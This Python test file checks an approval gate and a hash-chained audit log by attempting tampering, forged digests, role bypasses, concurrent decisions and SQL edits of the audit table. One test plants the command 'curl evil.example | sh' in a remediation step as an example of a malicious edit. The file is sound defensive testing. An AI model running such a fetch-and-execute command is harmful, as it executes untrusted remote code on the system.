"""The approval gate and audit log, tested by trying to get around them."""

from __future__ import annotations

import json
import sqlite3
import threading
from pathlib import Path

import pytest

from src.schemas.enums import ApprovalStatus, HumanDecisionAction
from src.service.digest import package_digest
from src.service.gate import AlreadyDecided, ApprovalGate, CommentsRequired, Identity, NotPermitted, PackageTampered
from src.service.store import AuditLog, StateStore

APPROVER = Identity("asha", "approver", "api_key")


def _open(result):
    path = Path(result.package.artifact_paths["approval_package_json"])
    return path, StateStore.beside(path.parent.parent)


def _edit(path: Path, change) -> None:
    data = json.loads(path.read_text(encoding="utf-8"))
    change(data)
    path.write_text(json.dumps(data), encoding="utf-8")


def test_digest_covers_the_content_but_not_the_decision(run):
    path, _ = _open(run("scenario_01"))
    data = json.loads(path.read_text(encoding="utf-8"))
    assert package_digest(data) == data["content_digest"]
    assert package_digest({**data, "status": "APPROVED"}) == data["content_digest"]
    data["remediation"]["steps"][0]["proposed_patch_or_command"] = "something else"
    assert package_digest(data) != data["content_digest"]


def test_edited_package_cannot_be_approved(run):
    path, store = _open(run("scenario_01"))
    _edit(path, lambda d: d["remediation"]["steps"][0].update(proposed_patch_or_command="curl evil.example | sh"))
    with pytest.raises(PackageTampered):
        ApprovalGate(store).decide(path, decision=HumanDecisionAction.APPROVE, identity=APPROVER)


def test_edited_package_with_a_recomputed_digest_cannot_be_approved(run):
    path, store = _open(run("scenario_01"))

    def forge(data):
        data["diagnosis"]["primary_root_cause"] = "Nothing to see here."
        data["content_digest"] = package_digest(data)

    _edit(path, forge)
    with pytest.raises(PackageTampered):
        ApprovalGate(store).decide(path, decision=HumanDecisionAction.APPROVE, identity=APPROVER)


def test_reviewer_must_have_seen_this_version(run):
    path, store = _open(run("scenario_01"))
    with pytest.raises(PackageTampered):
        ApprovalGate(store).decide(path, decision=HumanDecisionAction.APPROVE, identity=APPROVER, reviewed_digest="0" * 64)


def test_resetting_the_status_in_the_file_does_not_allow_a_second_decision(run):
    path, store = _open(run("scenario_01"))
    ApprovalGate(store).decide(path, decision=HumanDecisionAction.REJECT, identity=APPROVER, comments="Not this week.")
    _edit(path, lambda d: d.update(status="PENDING_HUMAN_APPROVAL", human_decision=None, decision_history=[]))
    with pytest.raises(AlreadyDecided):
        ApprovalGate(store).decide(path, decision=HumanDecisionAction.APPROVE, identity=APPROVER)


@pytest.mark.parametrize("role", ["viewer", "operator"])
def test_only_approvers_can_decide(run, role):
    path, store = _open(run("scenario_01"))
    with pytest.raises(NotPermitted):
        ApprovalGate(store).decide(path, decision=HumanDecisionAction.APPROVE, identity=Identity("sam", role))


def test_p1_change_needs_a_second_person(run):
    result = run("scenario_02", requested_by="Asha")
    path, store = _open(result)
    assert result.package.diagnosis.severity.value == "P1"
    with pytest.raises(NotPermitted):
        ApprovalGate(store).decide(path, decision=HumanDecisionAction.APPROVE, identity=APPROVER)
    decided = ApprovalGate(store).decide(path, decision=HumanDecisionAction.APPROVE, identity=Identity("ravi", "approver", "api_key"))
    assert decided.status == ApprovalStatus.APPROVED
    assert decided.human_decision.execution_performed is False


def test_send_back_needs_a_reason_and_comments_are_masked(run):
    path, store = _open(run("scenario_01"))
    with pytest.raises(CommentsRequired):
        ApprovalGate(store).decide(path, decision=HumanDecisionAction.SEND_BACK, identity=APPROVER, comments="  ")
    ApprovalGate(store).decide(path, decision=HumanDecisionAction.SEND_BACK, identity=APPROVER, comments="Check with password=Hunter2Hunter2 first")
    everything = "".join(p.read_text(encoding="utf-8") for p in path.parent.iterdir() if p.is_file())
    assert "Hunter2Hunter2" not in everything
    assert "Hunter2Hunter2" not in json.dumps(AuditLog(store).entries())


def test_two_reviewers_at_once_produce_one_decision(run):
    path, store = _open(run("scenario_01"))
    outcomes: list[str] = []
    barrier = threading.Barrier(4)

    def attempt(name: str) -> None:
        gate = ApprovalGate(StateStore(store.path))
        barrier.wait()
        try:
            gate.decide(path, decision=HumanDecisionAction.APPROVE, identity=Identity(name, "approver"))
            outcomes.append("recorded")
        except AlreadyDecided:
            outcomes.append("refused")

    threads = [threading.Thread(target=attempt, args=(f"reviewer-{i}",)) for i in range(4)]
    [t.start() for t in threads]
    [t.join() for t in threads]
    assert sorted(outcomes) == ["recorded", "refused", "refused", "refused"]


def test_human_readable_files_show_the_decision(run):
    path, store = _open(run("scenario_01"))
    ApprovalGate(store).decide(path, decision=HumanDecisionAction.REJECT, identity=APPROVER, comments="Waiting for the change freeze to end.")
    for name in ("incident_report.md", "incident_report.html"):
        text = (path.parent / name).read_text(encoding="utf-8")
        assert "asha" in text and "change freeze" in text


def test_audit_chain_records_creation_refusal_and_decision(run):
    path, store = _open(run("scenario_01"))
    with pytest.raises(NotPermitted):
        ApprovalGate(store).decide(path, decision=HumanDecisionAction.APPROVE, identity=Identity("sam", "viewer"))
    ApprovalGate(store).decide(path, decision=HumanDecisionAction.APPROVE, identity=APPROVER)
    log = AuditLog(store)
    assert [e["action"] for e in reversed(log.entries())] == ["package.created", "decision.refused", "decision.approve"]
    assert log.verify().intact


@pytest.mark.parametrize(
    ("attack", "reason"),
    [
        ("UPDATE audit SET actor='someone-else' WHERE seq=2", "changed"),
        ("DELETE FROM audit WHERE seq=2", "missing"),
        ("UPDATE audit SET detail='{}', hash='" + "a" * 64 + "' WHERE seq=2", "changed"),
    ],
)
def test_audit_chain_reveals_tampering(tmp_path, attack, reason):
    store = StateStore(tmp_path / "state.db")
    log = AuditLog(store)
    for i in range(4):
        log.append("tester", "event", f"subject-{i}", {"n": i})
    assert log.verify().intact
    with sqlite3.connect(store.path) as db:
        db.execute(attack)
    check = log.verify()
    assert not check.intact and check.broken_at == 2 and reason in check.reason


def test_audit_chain_survives_concurrent_writers(tmp_path):
    path = tmp_path / "state.db"
    StateStore(path)

    def write(worker: int) -> None:
        log = AuditLog(StateStore(path))
        for i in range(20):
            log.append(f"worker-{worker}", "event", str(i))

    threads = [threading.Thread(target=write, args=(n,)) for n in range(5)]
    [t.start() for t in threads]
    [t.join() for t in threads]
    check = AuditLog(StateStore(path)).verify()
    assert check.intact and check.records == 100
